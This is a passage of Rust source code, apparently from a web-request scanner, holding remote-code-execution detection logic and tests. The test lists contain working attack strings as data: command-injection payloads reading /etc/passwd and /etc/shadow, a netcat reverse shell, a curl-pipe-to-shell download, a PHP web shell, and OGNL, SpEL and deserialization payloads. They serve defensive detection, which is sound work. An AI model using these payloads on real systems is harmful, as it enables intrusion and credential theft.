            let jquery = close.is_some_and(|c| c + 1 < b.len() && b[c + 1] == b'.');
            if !jquery {
                out.push(Hit {
                    rule: Rule::RceSubstitution,
                    start: at,
                    end: (end + 24).min(b.len()),
                });
                return;
            }
        }
    }
    // `cmd ...`
    let ticks: Vec<usize> = memchr::memchr_iter(b'`', b).collect();
    for pair in ticks.chunks(2) {
        let open = pair[0];
        let (k, _) = skip_space(b, open + 1);
        let (name, end) = read_command(b, k);
        let strong = STRONG.contains(&name.as_str());
        let argcmd = ARGCMD.contains(&name.as_str());
        if !strong && !argcmd {
            continue;
        }
        let close = pair.get(1).copied().unwrap_or(b.len());
        let glued = open == 0 || !is_ws(b[open - 1]);
        let (after, spaced) = skip_space(b, end);
        let net = matches!(
            name.as_str(),
            "nslookup" | "dig" | "ping" | "curl" | "wget" | "nc" | "ncat" | "telnet" | "ssh"
        );
        let args_ok = if strong {
            after >= close || b[after] == b'-' || b[after] == b'/'
        } else {
            spaced && (arg_looks_shell(b, after) || net && arg_is_host(b, after))
        };
        if glued && args_ok {
            out.push(Hit {
                rule: Rule::RceSubstitution,
                start: open,
                end: (close + 1).min(b.len()),
            });
            return;
        }
    }
}

/// Per-regex timing for `detect::cost::analyzer_cost` (manual profiling aid).
#[cfg(test)]
pub(crate) fn cost(text: &str, lower: &str) {
    let r = Rce::new();
    let mut hits = Vec::new();
    let t = |name: &str, f: &mut dyn FnMut()| {
        let mut best = f64::MAX;
        for _ in 0..7 {
            let s = std::time::Instant::now();
            f();
            best = best.min(s.elapsed().as_secs_f64() * 1e3);
        }
        println!("  rce {name:>14} {best:8.3} ms");
    };
    t("shell_cmds", &mut || {
        hits.clear();
        shell_commands(lower, &mut hits)
    });
    for (name, re) in [
        ("reverse", &r.reverse),
        ("download", &r.download),
        ("powershell", &r.powershell),
        ("wincmd", &r.wincmd),
        ("php_split", &r.php_split),
        ("script", &r.script),
        ("asp_shell", &r.asp_shell),
        ("java", &r.java),
        ("gadget", &r.gadget),
        ("ldap", &r.ldap),
        ("php_exec", &r.php_exec),
        ("php_misc", &r.php_misc),
    ] {
        t(name, &mut || {
            std::hint::black_box(re.find(lower));
        });
    }
    t("ldap_gate", &mut || {
        std::hint::black_box(ldap_gate(lower.as_bytes()));
    });
    t("deser_markers", &mut || {
        hits.clear();
        deser_markers(text, lower, &mut hits)
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(s: &str) -> Vec<&'static str> {
        let r = Rce::new();
        let mut out = Vec::new();
        let lower = s.to_ascii_lowercase();
        r.scan(
            s,
            &lower,
            "q",
            true,
            super::super::test_gates(&lower),
            &mut out,
        );
        out.iter().map(|h| h.rule.id()).collect()
    }

    #[test]
    fn attacks() {
        for p in [
            ";id",
            "| cat /etc/passwd",
            "ax--exec=`id`--remote=origin",
            "`ping acs.14z6oc22.example.com`",
            "{pboot:if(1)}file_put_contents/**/('x.php','<?php phpinfo();?>'){/pboot:if}",
            "{dede:field name='source' runphp='yes'}echo md5(1);{/dede:field}",
            "script::Runtime r = Runtime.getRuntime(); r.exec(\"touch /tmp/mvel\");",
            "index/\\think\\app/invokefunction",
            "#req=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletRequest')",
            ",chr(97)) or 1: print chr(121)+chr(101)+chr(115)",
            "$(whoami)",
            "`id`",
            "a && whoami",
            ";cat${IFS}/etc/passwd",
            "nc -e /bin/sh 10.0.0.1 4444",
            "curl http://x.y/s.sh | sh",
            "powershell -enc SQBFAFgA",
            "<?php system($_GET['c']); ?>",
            "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}",
            "T(java.lang.Runtime).getRuntime().exec('id')",
            "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA",
            "O:8:\"stdClass\":1:{s:1:\"a\";i:1;}",
            "() { :; }; /bin/bash -c id",
            "{\"$type\":\"System.Windows.Data.ObjectDataProvider, PresentationFramework\"}",
            ";{cat,/etc/passwd}",
        ] {
            assert!(!ids(p).is_empty(), "missed {p}");
        }
    }

    #[test]
    fn benign() {
        for p in [
            "Tom & Jerry; cat videos",
            "R&D department",
            "Runtime.getRuntime().availableProcessors()",
            "{if:condition}hello{/if}",
            "_rvJvfd!2BwTCF6v;w&/DihqT@SidKDvO^Fm",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Run `npm install` first",
            "$(document).ready(function(){})",
            "the solar system (planets)",
            "Bring photo; ID required",
            "salt & pepper",
        ] {
            assert!(ids(p).is_empty(), "FP on {p}: {:?}", ids(p));
        }
    }
}

#[cfg(test)]
mod obfuscation_tests {
    use super::*;

    fn hit(s: &str) -> bool {
        let mut h = Vec::new();
        shell_commands(&s.to_ascii_lowercase(), &mut h);
        !h.is_empty()
    }

    #[test]
    fn wildcards_empty_expansions_and_line_breaks() {
        for s in [
            "127.0.0.1;/b?n/c?t /e?c/p?sswd",
            "127.0.0.1\n/b?n/c?t /etc/passwd",
            ";/???/??t /etc/passwd",
            ";u$@name -a",
            ";who$1ami",
            ";w*ami",
            ";ca${}t /etc/shadow",
        ] {
            assert!(hit(s), "{s:?}");
        }
        for s in [
            "Requirements:\nPython 3.12",
            "what? is this; c?",
            "price $10; see /docs/faq",
            "/usr/share/doc\n/home/user",
            "a; ???",
        ] {
            assert!(!hit(s), "{s:?}");
        }
        assert_eq!(glob_command("c?t"), Some("cat"));
        assert_eq!(glob_command("???"), None);
    }
}
